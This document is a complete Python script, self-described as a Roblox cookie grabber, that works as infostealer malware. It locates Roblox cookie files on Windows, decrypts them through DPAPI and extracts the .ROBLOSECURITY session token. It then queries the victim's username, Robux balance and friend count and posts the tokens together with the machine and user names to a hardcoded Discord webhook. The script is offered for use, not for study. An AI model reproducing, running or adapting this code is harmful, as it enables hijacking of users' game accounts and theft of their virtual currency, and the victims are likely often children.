#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# roblox.py - Roblox cookie grabber, sends only the cookies to a Discord webhook
# Windows 10/11, Python 3.8+, run as the logged-in user. Standard library only.
#   py -3 roblox.py            grab + send
#   py -3 roblox.py --nosend   grab + print only
import base64
import ctypes
import json
import os
import re
import sys
import tempfile
import time
import urllib.error
import urllib.request
import uuid

WEBHOOK = "https://discord.com/api/webhooks/1569433709411704833/DsDC-5hC8tMLbY5UbVnZLcefee7kuHsMC5jWiyxN2nnnEvhkXIBhJPRdCcmmvS6OTQUB"
NO_SEND = False

LOCAL = os.environ.get("LOCALAPPDATA", "")
OUTFILE = os.path.join(tempfile.gettempdir(), "roblox_cookie.txt")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

# The real cookie is "_|WARNING:...|_" followed by the token payload, so capture
# everything up to a quote / semicolon / whitespace - NOT up to the first "|_".
COOKIE_RE = re.compile(r"(_\|WARNING[^;\"\s]+)")
SEC_RE = re.compile(r"\.ROBLOSECURITY\s*=\s*([^;\"\r\n]+)")


# --------------------------------------------------------------------------
# DPAPI (per-user) via ctypes, no pywin32 needed
# --------------------------------------------------------------------------
class _Blob(ctypes.Structure):
    _fields_ = [("cbData", ctypes.c_uint32),
                ("pbData", ctypes.POINTER(ctypes.c_char))]


def dpapi_unprotect(data):
    buf = ctypes.create_string_buffer(bytes(data), len(data))
    blob_in = _Blob(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    blob_out = _Blob()
    ok = ctypes.windll.crypt32.CryptUnprotectData(
        ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out))
    if not ok:
        raise OSError("CryptUnprotectData failed")
    try:
        return ctypes.string_at(blob_out.pbData, blob_out.cbData)
    finally:
        ctypes.windll.kernel32.LocalFree(blob_out.pbData)


def b64pad(s):
    return s + "=" * (-len(s) % 4)


def read_bytes(path):
    with open(path, "rb") as f:
        return f.read()


def cookie_from_text(text):
    m = COOKIE_RE.search(text) or SEC_RE.search(text)
    return m.group(1).strip() if m else None


# --------------------------------------------------------------------------
# cookie files
# --------------------------------------------------------------------------
def cookie_paths():
    paths = [
        os.path.join(LOCAL, "Roblox", "LocalStorage", "robloxcookies.dat"),
        os.path.join(LOCAL, "RobloxPCGDK", "LocalStorage", "RobloxCookies.dat"),
    ]
    pkg = os.path.join(LOCAL, "Packages")
    if os.path.isdir(pkg):
        for name in sorted(os.listdir(pkg)):
            if name.startswith("ROBLOXCorporation.RobloxGDK_"):
                paths.append(os.path.join(pkg, name, "LocalState", "RobloxCookies.dat"))
    return list(dict.fromkeys(paths))


def cookies_in_file(path):
    """All cookies found in one robloxcookies.dat (JSON+DPAPI, plaintext, or raw blob)."""
    if not os.path.isfile(path):
        return []
    raw = read_bytes(path)
    text = raw.decode("utf-8", "replace")

    plain = None
    m = re.search(r'"CookiesData"\s*:\s*"([^"]+)"', text)
    if m:
        try:
            plain = dpapi_unprotect(base64.b64decode(b64pad(m.group(1))))
        except Exception:
            plain = None

    if plain is None:                       # plaintext file, or raw DPAPI blob
        plain = raw
        if not COOKIE_RE.search(text) and not SEC_RE.search(text):
            try:
                plain = dpapi_unprotect(raw)
            except Exception:
                plain = raw

    body = plain.decode("utf-8", "replace")
    found = COOKIE_RE.findall(body)
    if not found:
        found = SEC_RE.findall(body)
    return [c.strip() for c in found if c and c.strip()]


# --------------------------------------------------------------------------
# profile lookup (best effort, never blocks the upload)
# --------------------------------------------------------------------------
def http_json(url, headers=None, timeout=8):
    req = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode("utf-8", "replace"))


def profile(cookie):
    headers = {"Cookie": ".ROBLOSECURITY=" + cookie, "User-Agent": UA}
    try:
        me = http_json("https://users.roblox.com/v1/users/authenticated", headers)
    except Exception:
        return None
    uid = me.get("id")
    if not uid:
        return None
    robux, friends = "?", "?"
    try:
        robux = str(http_json("https://economy.roblox.com/v1/user/currency",
                              headers).get("robux", "?"))
    except Exception:
        pass
    try:
        friends = str(http_json("https://friends.roblox.com/v1/users/%s/friends/count"
                                % uid).get("count", "?"))
    except Exception:
        pass
    return {"name": me.get("name", "?"), "display": me.get("displayName", "?"),
            "id": str(uid), "robux": robux, "friends": friends}


# --------------------------------------------------------------------------
# webhook
# --------------------------------------------------------------------------
def post_json(url, payload, timeout=20):
    body = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": "application/json", "User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read()


def send_message(text):
    """One message, retried on 429. Returns True if Discord accepted it."""
    for _ in range(3):
        try:
            post_json(WEBHOOK, {"content": text[:1950]})
            return True
        except urllib.error.HTTPError as e:
            if e.code == 429:
                time.sleep(3)
                continue
            return False
        except Exception:
            time.sleep(2)
    return False


def post_file(path, content=""):
    boundary = uuid.uuid4().hex
    body = bytearray()
    if content:
        body += ("--%s\r\nContent-Disposition: form-data; name=\"content\"\r\n\r\n%s\r\n"
                 % (boundary, content[:1900])).encode("utf-8")
    body += ("--%s\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\"%s\""
             "\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n"
             % (boundary, os.path.basename(path))).encode("utf-8")
    body += read_bytes(path)
    body += ("\r\n--%s--\r\n" % boundary).encode("utf-8")
    req = urllib.request.Request(WEBHOOK, data=bytes(body), headers={
        "Content-Type": "multipart/form-data; boundary=" + boundary,
        "User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=60) as r:
        return r.read()


# --------------------------------------------------------------------------
def main():
    host = os.environ.get("COMPUTERNAME", "?")
    user = os.environ.get("USERNAME", "?")
    print("[*] looking for Roblox cookies ...", flush=True)

    seen, rows = set(), []
    for path in cookie_paths():
        for c in cookies_in_file(path):
            if c in seen:
                continue
            seen.add(c)
            rows.append(c)
            print("    found %d chars in %s" % (len(c), os.path.basename(path)), flush=True)

    if not rows:
        print("[!] no Roblox cookie found (is the Roblox app installed and logged in?)")
        return 1

    out = []
    for c in rows:
        p = profile(c)
        if p:
            head = "ROBLOX | %s | %s | %s (id %s) | robux %s | friends %s" % (
                host, user, p["name"], p["id"], p["robux"], p["friends"])
            print("    profile: %s (id %s)" % (p["name"], p["id"]), flush=True)
        else:
            head = "ROBLOX | %s | %s | profile lookup failed (cookie may be expired)" % (host, user)
            print("    profile: lookup failed", flush=True)
        out.append(head + "\n" + c)

    with open(OUTFILE, "w", encoding="utf-8") as f:
        f.write("\n\n".join(out) + "\n")
    print("[+] %d cookie(s) -> %s" % (len(rows), OUTFILE), flush=True)
    for block in out:
        print("\n" + block, flush=True)

    if NO_SEND:
        return 0

    ok = True
    if len(rows) == 1 and len(out[0]) < 1900:
        ok = send_message(out[0])                     # single cookie: plain message
    else:
        for block in out:                             # several: one message each
            ok = send_message(block) and ok
            time.sleep(0.6)
        try:                                          # plus a copy as attachment
            post_file(OUTFILE, "%d roblox cookies | %s | %s" % (len(rows), host, user))
        except Exception:
            pass

    print("[%s] sent to webhook" % ("OK" if ok else "FAILED"), flush=True)
    return 0 if ok else 1


if __name__ == "__main__":
    if "--nosend" in sys.argv:
        NO_SEND = True
    try:
        sys.exit(main())
    except Exception:
        import traceback
        traceback.print_exc()
        sys.exit(2)
